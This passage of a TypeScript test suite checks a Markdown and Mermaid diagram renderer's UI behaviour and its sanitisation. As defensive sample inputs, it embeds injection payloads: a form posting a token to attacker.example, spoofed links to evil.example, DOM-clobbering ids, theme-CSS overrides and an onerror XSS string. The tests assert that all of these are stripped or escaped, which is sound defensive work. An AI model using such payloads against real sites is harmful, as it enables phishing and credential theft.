      canvas.dispatchEvent(plainWheel);
    });
    expect(plainWheel.defaultPrevented).toBe(false);
    expect(figure!.textContent).toContain("100%");

    const ctrlWheel = new WheelEvent("wheel", {
      deltaY: -100,
      ctrlKey: true,
      bubbles: true,
      cancelable: true,
    });
    await React.act(async () => {
      canvas.dispatchEvent(ctrlWheel);
    });
    expect(ctrlWheel.defaultPrevented).toBe(true);
    expect(figure!.textContent).toContain("112%");

    const metaWheel = new WheelEvent("wheel", {
      deltaY: 100,
      metaKey: true,
      bubbles: true,
      cancelable: true,
    });
    await React.act(async () => {
      canvas.dispatchEvent(metaWheel);
    });
    expect(metaWheel.defaultPrevented).toBe(true);
    expect(figure!.textContent).toContain("100%");

    // Copy button writes verbatim code, has no .md-copy-btn collision, and sibling portal clicks do not bubble into MarkdownRenderer.handleClick
    const copyBtn = Array.from(figure!.querySelectorAll("button")).find((b) =>
      b.textContent?.includes("Copy"),
    )!;
    expect(copyBtn.classList.contains("md-copy-btn")).toBe(false);
    await React.act(async () => {
      copyBtn.click();
    });
    expect(clipboardWrite).toHaveBeenCalledWith("flowchart LR\n  FirstSpec --> End");
    expect(copyBtn.textContent).toContain("Copied");
    expect(onNavigateSpec).not.toHaveBeenCalled();

    const portalProbeLink = document.createElement("a");
    portalProbeLink.setAttribute("data-spec-ref", "CNT-SHOULD-NOT-FIRE");
    portalProbeLink.setAttribute("href", "#spec/CNT-SHOULD-NOT-FIRE");
    portalProbeLink.textContent = "Probe";
    figure!.appendChild(portalProbeLink);
    await React.act(async () => {
      portalProbeLink.click();
    });
    portalProbeLink.remove();
    expect(onNavigateSpec).not.toHaveBeenCalled();

    const realSpecLink = mountedContainer.querySelector<HTMLAnchorElement>('a[data-spec-ref="CNT-DEMO-PORTAL"]')!;
    expect(realSpecLink).not.toBeNull();
    await React.act(async () => {
      realSpecLink.click();
    });
    expect(onNavigateSpec).toHaveBeenCalledWith("CNT-DEMO-PORTAL");

    // Neighboring non-Mermaid code block copy bar remains intact
    const codeCopyBtn = mountedContainer.querySelector(".md-copy-btn");
    expect(codeCopyBtn?.textContent).toBe("Copy");

    // View Source / View Diagram toggle
    const toggleBtn = Array.from(figure!.querySelectorAll("button")).find((b) =>
      b.textContent?.includes("View Source"),
    )!;
    expect(toggleBtn.hasAttribute("aria-pressed")).toBe(false);
    await React.act(async () => {
      toggleBtn.click();
    });
    expect(toggleBtn.textContent).toContain("View Diagram");
    expect(toggleBtn.hasAttribute("aria-pressed")).toBe(false);
    expect(figure!.querySelector("pre code")?.textContent).toContain("FirstSpec --> End");
    await React.act(async () => {
      toggleBtn.click();
    });
    expect(toggleBtn.textContent).toContain("View Source");

    // Reactive dark mode toggle
    const themesBefore = renderedThemes.length;
    await React.act(async () => {
      document.documentElement.classList.add("dark");
    });
    await flushUi();
    expect(renderedThemes.length).toBeGreaterThan(themesBefore);
    expect(renderedThemes[renderedThemes.length - 1]).toBe("dark");

    // Switch between specs with identical placeholder HTML
    const secondDoc = ["```mermaid", "flowchart LR", "  SecondSpec --> Done", "```", ""].join("\n");
    const firstSingleDoc = ["```mermaid", "flowchart LR", "  FirstSpec --> Done", "```", ""].join("\n");

    await rerender(React.createElement(MarkdownRenderer, { content: firstSingleDoc }));
    await flushUi();
    expect(mountedContainer.querySelector(".md-mermaid-slot svg[id^='eidos-mermaid-']")?.textContent).toContain("FirstSpec");

    await rerender(React.createElement(MarkdownRenderer, { content: secondDoc }));
    await flushUi();
    expect(mountedContainer.querySelector(".md-mermaid-slot svg[id^='eidos-mermaid-']")?.textContent).toContain("SecondSpec");

    // Error-to-valid recovery
    const brokenDoc = ["```mermaid", "MALFORMED DIAGRAM", "```", ""].join("\n");
    await rerender(React.createElement(MarkdownRenderer, { content: brokenDoc }));
    await flushUi();
    const alerts = mountedContainer.querySelectorAll('[role="alert"]');
    expect(alerts).toHaveLength(1);
    expect(alerts[0].textContent).toContain("Unable to render diagram.");
    expect(alerts[0].textContent).not.toContain("CMP-LEAK-999");
    expect(mountedContainer.querySelector(".md-mermaid-slot pre code")?.textContent).toContain("MALFORMED DIAGRAM");

    await rerender(React.createElement(MarkdownRenderer, { content: secondDoc }));
    await flushUi();
    expect(mountedContainer.querySelectorAll('[role="alert"]')).toHaveLength(0);
    expect(mountedContainer.querySelector(".md-mermaid-slot svg[id^='eidos-mermaid-']")?.textContent).toContain("SecondSpec");

    // Empty Mermaid block fallback
    const emptyMermaidDoc = ["```mermaid", "   ", "```", ""].join("\n");
    await rerender(React.createElement(MarkdownRenderer, { content: emptyMermaidDoc }));
    await flushUi();
    expect(mountedContainer.querySelectorAll('[role="alert"]')).toHaveLength(1);
    const emptyToggleBtn = Array.from(mountedContainer.querySelectorAll("button")).find((b) =>
      b.textContent?.includes("View Source"),
    )!;
    await React.act(async () => {
      emptyToggleBtn.click();
    });
    expect(mountedContainer.textContent).toContain("No diagram source provided.");

    // Empty content -> valid content transition
    await rerender(React.createElement(MarkdownRenderer, { content: "" }));
    await flushUi();
    expect(mountedContainer.querySelectorAll(".md-mermaid-slot")).toHaveLength(0);
    await rerender(React.createElement(MarkdownRenderer, { content: secondDoc }));
    await flushUi();
    expect(mountedContainer.querySelector(".md-mermaid-slot svg[id^='eidos-mermaid-']")?.textContent).toContain("SecondSpec");
  });

  test("MermaidDiagram bounds height, clamps non-zero autoFit, honors ResizeObserver/resetTo100/Expand, and preserves wheelZoom='always' for DesignView", async () => {
    const mermaid = await loadMermaid();
    vi.spyOn(mermaid, "initialize").mockImplementation(() => undefined);
    vi.spyOn(mermaid, "render").mockImplementation(async (uid: string, src: string) => {
      if (src.includes("BROKEN_STANDALONE")) {
        throw new Error("Standalone parse failure");
      }
      return {
        svg: `<svg id="${uid}" viewBox="0 -70 516 863"><rect width="516" height="863" /></svg>`,
        diagramType: "c4",
      };
    });

    const resizeCallbacks: Array<() => void> = [];
    const OriginalResizeObserver = globalThis.ResizeObserver;
    class MockResizeObserver {
      private cb: () => void;
      constructor(cb: ResizeObserverCallback) {
        this.cb = () => cb([], this as unknown as ResizeObserver);
      }
      observe() {
        resizeCallbacks.push(this.cb);
      }
      unobserve() {}
      disconnect() {}
    }
    globalThis.ResizeObserver = MockResizeObserver as unknown as typeof ResizeObserver;

    try {
      const { container: mountedContainer, rerender } = await mountElement(
        React.createElement(MermaidDiagram, {
          id: "tall-standalone",
          code: "C4Context\n  System(a, 'A')",
          minHeight: "320px",
          expandedHeight: "560px",
        }),
      );
      await waitUi(40);

      const canvas = mountedContainer.firstElementChild as HTMLDivElement;
      expect(canvas.style.height).toBe("320px");
      expect(canvas.style.minHeight).toBe("320px");

      const mockWidth = 700;
      let mockHeight = 320;
      Object.defineProperty(canvas, "clientWidth", { get: () => mockWidth, configurable: true });
      Object.defineProperty(canvas, "clientHeight", { get: () => mockHeight, configurable: true });

      await React.act(async () => {
        resizeCallbacks.forEach((cb) => cb());
      });
      await waitUi(40);
      expect(canvas.textContent).toContain("35%");

      mockHeight = 560;
      const expandBtn = canvas.querySelector<HTMLButtonElement>('button[aria-label="Expand viewport height"]')!;
      expect(expandBtn).not.toBeNull();
      await React.act(async () => {
        expandBtn.click();
      });
      await React.act(async () => {
        resizeCallbacks.forEach((cb) => cb());
      });
      await waitUi(250);
      expect(canvas.style.height).toBe("560px");
      expect(canvas.textContent).toContain("59%");

      const resetBtn = canvas.querySelector<HTMLButtonElement>('button[aria-label="Reset zoom to 100%"]')!;
      await React.act(async () => {
        resetBtn.click();
      });
      expect(canvas.textContent).toContain("100%");
      await React.act(async () => {
        resizeCallbacks.forEach((cb) => cb());
      });
      await waitUi(40);
      expect(canvas.textContent).toContain("100%");

      const fitBtn = canvas.querySelector<HTMLButtonElement>('button[aria-label="Fit entire diagram to screen"]')!;
      await React.act(async () => {
        fitBtn.click();
      });
      expect(canvas.textContent).toContain("59%");

      const plainWheel = new WheelEvent("wheel", { deltaY: -100, bubbles: true, cancelable: true });
      await React.act(async () => {
        canvas.dispatchEvent(plainWheel);
      });
      expect(plainWheel.defaultPrevented).toBe(true);
      expect(canvas.textContent).toContain("71%");

      await rerender(
        React.createElement(MermaidDiagram, {
          id: "tall-standalone",
          code: "BROKEN_STANDALONE",
        }),
      );
      await flushUi();
      expect(canvas.querySelector('[role="alert"]')?.textContent).toContain("Unable to render diagram.");
      expect(canvas.querySelector('button[aria-label="Zoom in"]')).toBeNull();
      expect(canvas.textContent).not.toContain("Drag to pan");
    } finally {
      globalThis.ResizeObserver = OriginalResizeObserver;
    }
  });

  test("handles trailing spaces on alert headers, comments inside blockquoted fences, and inline tilde lines with comments", async () => {
    const md = [
      "> [!NOTE]  ",
      "> Hardbreak alert body.",
      "",
      "> ```html",
      "> <!-- preserved inside blockquoted fence -->",
      "> ```",
      "",
      "~~~strike~~~ <!-- hidden trailing comment -->",
    ].join("\n");

    const res = await renderMarkdown(md);
    const tpl = document.createElement("template");
    tpl.innerHTML = res.html;

    const alert = tpl.content.querySelector(".md-alert-note");
    expect(alert).not.toBeNull();
    expect(alert?.textContent).toContain("Hardbreak alert body.");

    const code = tpl.content.querySelector("blockquote pre code");
    expect(code?.textContent).toContain("<!-- preserved inside blockquoted fence -->");

    expect(res.html).not.toContain("hidden trailing comment");
  });
});

function runEidosPythonScript(pyScript: string): string {
  const candidates = [
    process.env.EIDOS_PYTHON,
    path.join(REPO_ROOT, ".venv/bin/python"),
    path.join(REPO_ROOT, ".venv/Scripts/python.exe"),
    "python3",
  ].filter((c): c is string => Boolean(c) && (c === "python3" || existsSync(c)));

  const srcPath = path.join(REPO_ROOT, "src");
  const pythonPath = process.env.PYTHONPATH
    ? `${srcPath}${path.delimiter}${process.env.PYTHONPATH}`
    : srcPath;
  let lastErr: unknown = null;
  for (const py of candidates) {
    try {
      return execFileSync(py, ["-c", pyScript], {
        cwd: REPO_ROOT,
        env: { ...process.env, PYTHONPATH: pythonPath },
        encoding: "utf-8",
        stdio: ["ignore", "pipe", "pipe"],
      });
    } catch (err) {
      lastErr = err;
    }
  }
  throw lastErr ?? new Error("No Python interpreter with eidos installed found (set EIDOS_PYTHON).");
}

describe("Markdown isolation, SpecReader TOC scoping, and real-Mermaid security & generator hardening", () => {
  let restorePolyfills: (() => void) | null = null;

  beforeAll(async () => {
    restorePolyfills = installMermaidJsdomPolyfills();
    // Re-initialize real Mermaid with dagre + dompurifyConfig after earlier tests that spied on mermaid.initialize
    await getConfiguredMermaid(false);
  });

  afterAll(() => {
    restorePolyfills?.();
    restorePolyfills = null;
  });

  afterEach(async () => {
    vi.useRealTimers();
    vi.restoreAllMocks();
    vi.unstubAllGlobals();
    await unmountAllMounted();
    document.documentElement.classList.remove("dark");
  });

  test("renderMarkdown enforces unique spec- ID isolation, escapes raw HTML spoofing, resolves CI/slug anchors, and hardens backslash/C0 links", async () => {
    const content = [
      "## Main Scroll",
      "",
      "## Overview",
      "",
      "## Overview",
      "",
      "## API & Auth",
      "",
      "Jump to [Overview](#Overview), [ExactCI](#SPEC-OVERVIEW), or [API](#API-Auth).",
      "",
      "[Rooted API Spec](/eidos/architecture/containers/api.md)",
      "",
      '<div id="root">Shadow Root</div>',
      '<div id="verified-rules">Shadow Rules</div>',
      '<a class="heading-anchor-link" href="https://evil.example/phish">Spoofed Anchor</a>',
      '<a class="md-spec-link" data-spec-ref="CAP-SPOOF" href="https://evil.example/fake">Spoofed Spec</a>',
      '<div class="listingblock"><div class="content"><div class="inner-wrap"><pre><code data-lang="ts">raw</code></pre></div></div></div>',
      "",
      "```ts",
      "const a = 1;",
      "```",
      "",
      "```python",
      "x = 2",
      "```",
      "",
      "[Backslash External](</\\\\evil.example/backslash>)",
      "[UNC External](<\\\\\\\\evil.example/unc>)",
      "[Protocol Relative](//evil.example/proto)",
    ].join("\n");

    const rendered = await renderMarkdown(content);

    expect(rendered.outline.some((item) => item.id === "spec-main-scroll")).toBe(true);
    expect(rendered.html).toContain('id="spec-main-scroll"');
    expect(rendered.html).not.toContain('id="main-scroll"');

    const frag = parseRenderedSvg(rendered.html);
    expect(frag.querySelector('[id="root"]')).toBeNull();
    expect(frag.querySelector('[id="spec-root"]')).toBeNull();
    expect(frag.querySelector(".inner-wrap")).toBeNull();
    expect(frag.querySelector(".listingblock")).toBeNull();

    const overviewIds = Array.from(frag.querySelectorAll('[id^="spec-overview"]')).map((el) => el.id);
    expect(overviewIds).toEqual(["spec-overview", "spec-overview-2"]);
    expect(new Set(overviewIds).size).toBe(overviewIds.length);
    expect(frag.querySelector("h2#spec-overview")).not.toBeNull();
    expect(frag.querySelector("#spec-verified-rules")).toBeNull();

    const jumpParagraph = Array.from(frag.querySelectorAll("p")).find((p) =>
      p.textContent?.includes("Jump to"),
    )!;
    expect(Array.from(jumpParagraph.querySelectorAll("a")).map((a) => a.getAttribute("href"))).toEqual([
      "#spec-overview",
      "#spec-overview",
      "#spec-api-auth",
    ]);

    const blocks = Array.from(frag.querySelectorAll(".md-code-block"));
    expect(blocks).toHaveLength(2);
    expect(blocks[0].querySelector("pre")?.previousElementSibling?.classList.contains("md-code-bar")).toBe(true);
    expect(blocks[0].querySelector("pre")?.previousElementSibling?.textContent).toContain("ts");
    expect(blocks[1].querySelector("pre")?.previousElementSibling?.textContent).toContain("python");

    const rootedLink = frag.querySelector('a[data-spec-ref="/eidos/architecture/containers/api.md"]');
    expect(rootedLink).not.toBeNull();
    expect(rootedLink?.classList.contains("md-spec-link")).toBe(true);
    expect(frag.querySelector('a[data-spec-ref="CAP-SPOOF"]')).toBeNull();
    expect(
      Array.from(frag.querySelectorAll("a.heading-anchor-link")).every((a) =>
        (a.getAttribute("href") || "").startsWith("#spec-"),
      ),
    ).toBe(true);

    const anchors = Array.from(frag.querySelectorAll("a"));
    for (const label of ["Backslash External", "UNC External", "Protocol Relative"]) {
      const extLink = anchors.find((a) => a.textContent === label);
      expect(extLink, `Missing ${label}`).toBeTruthy();
      expect(extLink?.getAttribute("target")).toBe("_blank");
      expect(extLink?.getAttribute("rel")).toBe("noopener noreferrer");
      expect(extLink?.classList.contains("md-external-link")).toBe(true);
    }
  });

  test("MarkdownRenderer copy double-click restores original label, handles clipboard errors/absence, and scopes #anchors locally", async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.defineProperty(navigator, "clipboard", {
      value: { writeText },
      configurable: true,
    });

    const md = "```python\nprint(1)\n```\n\n## Overview Section\n\nSee [Jump to Overview](#overview-section).\n";
    const { container } = await mountElement(
      React.createElement(
        "div",
        null,
        React.createElement("div", { "data-testid": "doc-one" }, React.createElement(MarkdownRenderer, { content: md })),
        React.createElement("div", { "data-testid": "doc-two" }, React.createElement(MarkdownRenderer, { content: md })),
      ),
    );
    for (let i = 0; i < 20; i += 1) {
      if (container.querySelector(".md-copy-btn")) break;
      await waitUi(10);
    }

    vi.useFakeTimers();
    const docOne = container.querySelector('[data-testid="doc-one"]')!;
    const docTwo = container.querySelector('[data-testid="doc-two"]')!;

    const copyBtn = docOne.querySelector<HTMLButtonElement>(".md-copy-btn")!;
    expect(copyBtn).not.toBeNull();
    const initialLabel = copyBtn.textContent;
    await React.act(async () => {
      copyBtn.click();
      await Promise.resolve();
    });
    expect(copyBtn.textContent).toBe("Copied");
    await React.act(async () => {
      vi.advanceTimersByTime(500);
      copyBtn.click();
      await Promise.resolve();
    });
    await React.act(async () => {
      vi.advanceTimersByTime(2000);
    });
    expect(copyBtn.textContent).toBe(initialLabel);

    writeText.mockRejectedValueOnce(new Error("Clipboard blocked"));
    await React.act(async () => {
      copyBtn.click();
      await Promise.resolve();
      await Promise.resolve();
    });
    expect(copyBtn.textContent).toBe(initialLabel);
    expect(copyBtn.classList.contains("is-copied")).toBe(false);

    Object.defineProperty(navigator, "clipboard", {
      value: undefined,
      configurable: true,
    });
    await React.act(async () => {
      copyBtn.click();
      await Promise.resolve();
    });
    expect(copyBtn.textContent).toBe(initialLabel);
    expect(copyBtn.classList.contains("is-copied")).toBe(false);

    const headingOne = docOne.querySelector<HTMLElement>("#spec-overview-section")!;
    const headingTwo = docTwo.querySelector<HTMLElement>("#spec-overview-section")!;
    expect(headingOne).not.toBeNull();
    expect(headingTwo).not.toBeNull();
    const scrollOne = vi.fn();
    const scrollTwo = vi.fn();
    headingOne.scrollIntoView = scrollOne;
    headingTwo.scrollIntoView = scrollTwo;

    const linkTwo = docTwo.querySelector<HTMLAnchorElement>('a[href="#spec-overview-section"]')!;
    expect(linkTwo).not.toBeNull();
    await React.act(async () => {
      linkTwo.click();
    });
    expect(scrollTwo).toHaveBeenCalledTimes(1);
    expect(scrollOne).not.toHaveBeenCalled();
  });

  test("SpecReader scopes TOC element lookups to stageRef and DocumentMermaidBlock copies trimmed verbatim source", async () => {
    const externalDecoy = document.createElement("div");
    externalDecoy.id = "spec-overview";
    const decoyScrollSpy = vi.fn();
    externalDecoy.scrollIntoView = decoyScrollSpy;
    document.body.appendChild(externalDecoy);

    try {
      const spec: SpecReaderItem = {
        id: "CAP-SCOPED",
        title: "Scoped Reader",
        type: "product/capability",
        body: "# Scoped Reader\n\n## Overview\nScoped body content.\n\n## Details\nMore details.\n",
      };
      const labelIndex = buildEntityLabelIndex({ specs: [spec as never] });
      const { container } = await mountElement(
        React.createElement(
          EntityLabelProvider,
          { value: labelIndex },
          React.createElement(SpecReader, { spec }),
        ),
      );
      await waitUi(60);

      const stageHeading = container.querySelector("h2#spec-overview") as HTMLElement | null;
      expect(stageHeading).not.toBeNull();
      const stageScrollSpy = vi.fn();
      stageHeading!.scrollIntoView = stageScrollSpy;

      const tocLink = container.querySelector('aside a[href="#spec-overview"]') as HTMLAnchorElement | null;
      expect(tocLink).not.toBeNull();
      await React.act(async () => {
        tocLink!.click();
      });
      expect(stageScrollSpy).toHaveBeenCalledTimes(1);
      expect(decoyScrollSpy).not.toHaveBeenCalled();
    } finally {
      externalDecoy.remove();
    }

    const writeText = vi.fn().mockResolvedValue(undefined);
    Object.defineProperty(navigator, "clipboard", {
      value: { writeText },
      configurable: true,
    });
    const rawCode = "\n  flowchart LR\n    A --> B\n  ";
    const { container: blockContainer } = await mountElement(
      React.createElement(DocumentMermaidBlock, { code: rawCode, index: 0, title: "Flow" }),
    );
    const copyBtn = blockContainer.querySelector<HTMLButtonElement>('button[aria-label="Copy diagram source"]');
    expect(copyBtn).not.toBeNull();
    await React.act(async () => {
      copyBtn!.click();
    });
    expect(writeText).toHaveBeenCalledTimes(1);
    expect(String(writeText.mock.calls[0][0])).toBe("flowchart LR\n    A --> B");
  });

  test("real mermaid@12.4.1 neutralizes forbidden HTML tags, media elements, clobbering attrs, and %%{init}%% overrides, and MermaidDiagram mounts sanitized SVG", async () => {
    const restorePolyfills = installMermaidJsdomPolyfills();
    try {
      const attackDiagram = [
        "flowchart LR",
        `  A["<form action='https://attacker.example/steal'><input name='tok'><button>Go</button></form>"]`,
        `  B["<dialog open>Trap</dialog><div popover='auto'>Pop</div>"]`,
        `  C["<audio src='https://attacker.example/a.mp3'></audio><video poster='https://attacker.example/p.png'></video><img src='https://attacker.example/i.png'>"]`,
        `  D["<div id='c4DiagramContainer'><a data-spec-ref='CNT-SPOOFED' href='#x'>Spoof</a></div>"]`,
        "  A --> B --> C --> D",
      ].join("\n");

      const { svg } = await renderMermaidSvg("a3-attacks", attackDiagram, false);
      const frag = parseRenderedSvg(svg);
      expect(frag.querySelector("svg")).not.toBeNull();
      expect(frag.querySelector("form, input, button, textarea, select, option, fieldset, dialog")).toBeNull();
      expect(frag.querySelector("[popover]")).toBeNull();
      expect(frag.querySelector("audio, video, source, track, picture, img, image, iframe, object, embed")).toBeNull();
      expect(frag.querySelector("#c4DiagramContainer")).toBeNull();
      expect(frag.querySelector("[data-spec-ref]")).toBeNull();
      for (const foreignEl of Array.from(frag.querySelectorAll("foreignObject"))) {
        expect(foreignEl.querySelector("[id]")).toBeNull();
        expect(foreignEl.querySelector("[name]")).toBeNull();
      }

      // PORTAL-2: Native Mermaid `secure` array denies themeCSS & fontFamily overrides via %%{init}%%
      const mermaid = await loadMermaid();
      mermaid.initialize(buildMermaidConfig(false));
      const directRes = await mermaid.render(
        "w2-portal2-secure-direct",
        '%%{init: {"themeCSS": ".node { background-image: url(https://example.invalid/direct.png); }", "fontFamily": "EvilFont"}}%%\ngraph TD\n  A[Safe] --> B[End]',
      );
      expect(directRes.svg).not.toContain("direct.png");
      expect(directRes.svg).not.toContain("EvilFont");
      document.getElementById("dw2-portal2-secure-direct")?.remove();

      // MermaidDiagram mounts sanitized SVG with zero injected forms or clobbering IDs
      const payload = [
        "flowchart LR",
        `  A["<form action='https://attacker.example/s'><input name='t'><button>Go</button></form>Safe"]`,
        `  B["<div id='c4DiagramContainer'><a data-spec-ref='CNT-SPOOFED' href='#x'>Ref</a></div>"]`,
        "  A --> B",
      ].join("\n");
      const { container } = await mountElement(
        React.createElement(MermaidDiagram, {
          id: "a3-component",
          code: payload,
          darkMode: false,
          allowFullscreen: false,
        }),
      );
      for (let i = 0; i < 40; i += 1) {
        if (container.querySelector("svg")) break;
        await waitUi(25);
      }
      const svgEl = container.querySelector("svg");
      expect(svgEl).not.toBeNull();
      expect(svgEl?.querySelector("form, input, button")).toBeNull();
      expect(svgEl?.querySelector("#c4DiagramContainer")).toBeNull();
      expect(svgEl?.querySelector("[data-spec-ref]")).toBeNull();
    } finally {
      restorePolyfills();
    }
  });

  test("real mermaid@12.4.1 renders legitimate C4, flowchart, sequence, ER, and state diagrams and preserves CSS child combinator '>' (PORTAL-1)", async () => {
    const restorePolyfills = installMermaidJsdomPolyfills();
    try {
      const c4Source = [
        "flowchart TB",
        `  SYS["<div style='padding:10px 14px;font-size:15px;'><b>Acme Platform</b><br/><i>Software System</i></div>"]`,
        `  MOD["<div style='padding:10px 14px;text-align:left;min-width:260px;max-width:400px;white-space:normal;word-break:break-word;line-height:1.45;'><b>Ledger Core</b><br/><span style='font-size:11px;color:#cbd5e1;'>Handles postings</span></div>"]`,
        `  SYS -->|"HTTPS"| MOD`,
        `  click MOD "https://example.com/docs" "Open docs" _blank`,
      ].join("\n");

      const c4Res = await renderMermaidSvg("a3-c4", c4Source, true);
      const c4Frag = parseRenderedSvg(c4Res.svg);
      expect(c4Frag.querySelector("svg")).not.toBeNull();
      expect(c4Frag.textContent).toContain("Acme Platform");
      expect(c4Frag.textContent).toContain("Ledger Core");
      expect(c4Frag.textContent).toContain("Handles postings");
      const styles = Array.from(c4Frag.querySelectorAll("foreignObject [style]"))
        .map((el) => el.getAttribute("style") || "")
        .join(";");
      expect(styles).toMatch(/display:\s*table/i);
      expect(styles).toMatch(/padding:\s*10px 14px/i);
      expect(styles).toMatch(/max-width:\s*400px/i);
      expect(styles).toMatch(/color:\s*#cbd5e1/i);
      expect(c4Frag.querySelector('a[href="https://example.com/docs"]')).not.toBeNull();

      // PORTAL-1: CSS child combinator `>` preserved for sequenceDiagram actor text and flowchart classDef >*
      const seq = [
        "sequenceDiagram",
        "  participant User",
        "  participant Portal",
        "  User->>Portal: Open dashboard",
        "  Portal-->>User: Render view",
      ].join("\n");
      const seqCss = parseRenderedSvg((await renderMermaidSvg("w2-portal1-seq", seq, false)).svg)
        .querySelector("style")?.textContent || "";
      expect(seqCss).toMatch(/text\.actor\s*>\s*tspan\s*\{[^}]*stroke:\s*none/i);

      const flow = [
        "flowchart LR",
        "  A[Gateway]:::accent --> B[Worker]",
        "  classDef accent fill:#1d5fd1,stroke:#0b3b8c,color:#ffffff",
      ].join("\n");
      const flowCss = parseRenderedSvg((await renderMermaidSvg("w2-portal1-classdef", flow, false)).svg)
        .querySelector("style")?.textContent || "";
      expect(flowCss).toMatch(/\.accent\s*>\s*\*\s*\{[^}]*fill:\s*(?:#1d5fd1|rgb\(\s*29,\s*95,\s*209\s*\))/i);
      expect(flowCss).toMatch(/\.accent\s+span\s*\{[^}]*color:\s*(?:#ffffff|rgb\(\s*255,\s*255,\s*255\s*\))/i);

      const benignDiagrams: Record<string, string> = {
        flowchart: "flowchart LR\n  Start[Start] --> Finish[Finish]",
        er: "erDiagram\n  ACCOUNT ||--o{ ENTRY : records\n  ACCOUNT { string id }",
        state: "stateDiagram-v2\n  [*] --> Idle\n  Idle --> Active : begin",
      };
      for (const [name, source] of Object.entries(benignDiagrams)) {
        const frag = parseRenderedSvg((await renderMermaidSvg(`a3-benign-${name}`, source, false)).svg);
        expect(frag.querySelector("svg"), `${name} should render <svg>`).not.toBeNull();
        expect(frag.querySelector("style"), `${name} should preserve Mermaid <style>`).not.toBeNull();
      }
    } finally {
      restorePolyfills();
    }
  });

  test("PORTAL-3: renderQueue timeout guard aborts hanging mermaid.render and allows subsequent renders", async () => {
    const restorePolyfills = installMermaidJsdomPolyfills();
    try {
      const mermaid = await loadMermaid();
      const renderSpy = vi.spyOn(mermaid, "render");
      renderSpy.mockImplementationOnce(
        () =>
          new Promise<{ svg: string; diagramType: string }>(() => {
            // Never resolves — simulates hung decode/layout
          }),
      );

      await expect(
        renderMermaidSvg("w2-portal3-hang", "graph TD\n  A --> B", false, { timeoutMs: 30 }),
      ).rejects.toThrow(/timed out/i);

      renderSpy.mockRestore();

      const recovered = await renderMermaidSvg("w2-portal3-recover", "graph TD\n  A[OK] --> B[Done]", false);
      expect(recovered.svg).toContain("<svg");
      expect(recovered.svg).toContain("OK");
    } finally {
      restorePolyfills();
    }
  });

  test("e2e Python Mermaid generators: reserved keywords, pipe labels, escaped contract HTML, and sanitized sequenceDiagram aliases parse and render safely", async () => {
    const restorePolyfills = installMermaidJsdomPolyfills();
    try {
      const pyScript = [
        "import json",
        "from eidos.portal.mermaid import (",
        "  _generate_screen_state_mermaid,",
        "  _extract_or_generate_flow_mermaid,",
        "  _generate_c4_containers_mermaid,",
        "  _humanize_explicit_mermaid_block,",
        ")",
        "state_diag = _generate_screen_state_mermaid(",
        "  'SCR-SETTINGS',",
        "  ['default', 'state', 'note', 'class', 'classDef', 'style', 'click', 'end', 'href', 'scale', '404'],",
        "  [{'from_state': 'default', 'to_state': 'state', 'action': 'open'}, {'from_state': 'state', 'to_state': '404', 'action': 'missing'}],",
        ")",
        "seq_kw = _extract_or_generate_flow_mermaid(",
        "  'FLOW-SYNC',",
        "  'cross_client',",
        "  [{'step': i + 1, 'client': c, 'title': f'Step {i + 1}', 'action': f'Call {c}'} for i, c in enumerate(['Box', 'End', 'Note', 'Loop', 'Alt', 'Par', 'par_over', 'Off', 'sequenceDiagram', 'Actor', 'Title', '404'])],",
        "  '',",
        ")",
        "c4_pipes = _generate_c4_containers_mermaid(",
        "  [",
        "    {'id': 'CNT-WEB', 'title': 'Web', 'container_type': 'web_app', 'dependencies': {'internal_containers': ['CNT-API']}, 'contracts': {'provides': [], 'consumes': ['CTR-GW']}},",
        "    {'id': 'CNT-API', 'title': 'API', 'container_type': 'service', 'dependencies': {'internal_containers': []}, 'contracts': {'provides': ['CTR-GW'], 'consumes': []}},",
        "  ],",
        "  contracts=[{'id': 'CTR-GW', 'title': 'Auth | Billing API', 'protocol': 'other', 'custom_protocol': 'gRPC | HTTP'}],",
        ")",
        "c4_html = _generate_c4_containers_mermaid(",
        "  [",
        "    {'id': 'CNT-WEB', 'title': 'Web', 'container_type': 'web_app', 'dependencies': {'internal_containers': ['CNT-API']}, 'contracts': {'provides': [], 'consumes': ['CTR-ORD']}},",
        "    {'id': 'CNT-API', 'title': 'API', 'container_type': 'service', 'dependencies': {'internal_containers': []}, 'contracts': {'provides': ['CTR-ORD'], 'consumes': []}},",
        "  ],",
        "  contracts=[{'id': 'CTR-ORD', 'title': 'Orders <img src=x onerror=alert(1)> <a href=\"https://evil.test\">x</a> <v2>', 'protocol': 'other', 'custom_protocol': 'gRPC <v2>'}],",
        ")",
        "seq_alias = _humanize_explicit_mermaid_block(",
        "  'sequenceDiagram\\n  participant CLT_WEB as CLT-WEB\\n  actor PER_DEV as PER-DEV\\n  PER_DEV->>CLT_WEB: Ping',",
        "  {'CLT-WEB': 'Ops; Admin #1 <v2> \"Portal\"\\nLine2', 'PER-DEV': 'Lead; Dev <Team>'},",
        ")",
        "print(json.dumps({'state': state_diag, 'seq_kw': seq_kw, 'c4_pipes': c4_pipes, 'c4_html': c4_html, 'seq_alias': seq_alias}))",
      ].join("\n");

      const generated = JSON.parse(runEidosPythonScript(pyScript)) as {
        state: string;
        seq_kw: string;
        c4_pipes: string;
        c4_html: string;
        seq_alias: string;
      };

      const mermaid = await loadMermaid();
      mermaid.initialize({ startOnLoad: false, layout: "dagre", securityLevel: "strict" });
      await expect(mermaid.parse(generated.state)).resolves.toBeTruthy();
      await expect(mermaid.parse(generated.seq_kw)).resolves.toBeTruthy();
      await expect(mermaid.parse(generated.c4_pipes)).resolves.toBeTruthy();
      await expect(mermaid.parse(generated.c4_html)).resolves.toBeTruthy();
      await expect(mermaid.parse(generated.seq_alias)).resolves.toBeTruthy();

      const { svg: c4Svg } = await mermaid.render("eidos-mermaid-v42-b4", generated.c4_html);
      const w1 = parseRenderedSvg(c4Svg);
      expect(w1.querySelectorAll("img")).toHaveLength(0);
      expect(w1.querySelectorAll("a")).toHaveLength(0);
      const contractEdgeLabel =
        w1.querySelector('g.edgeLabel:has(g.label[data-id="L_CNT_WEB_CNT_API_0"])') ||
        Array.from(w1.querySelectorAll("g.edgeLabel")).find((el) =>
          (el.textContent || "").includes("Orders"),
        );
      expect(contractEdgeLabel).toBeDefined();
      const labelText = contractEdgeLabel?.textContent || "";
      expect(labelText).toContain("<v2>");
      expect(labelText).toContain("<img src=x onerror=alert(1)>");
      expect(labelText).toContain("<a href='https://evil.test'>x</a>");
      expect(labelText).not.toContain("&&x27;");

      const { svg: seqSvg } = await mermaid.render("eidos-mermaid-v42-b5", generated.seq_alias);
      const w2 = parseRenderedSvg(seqSvg);
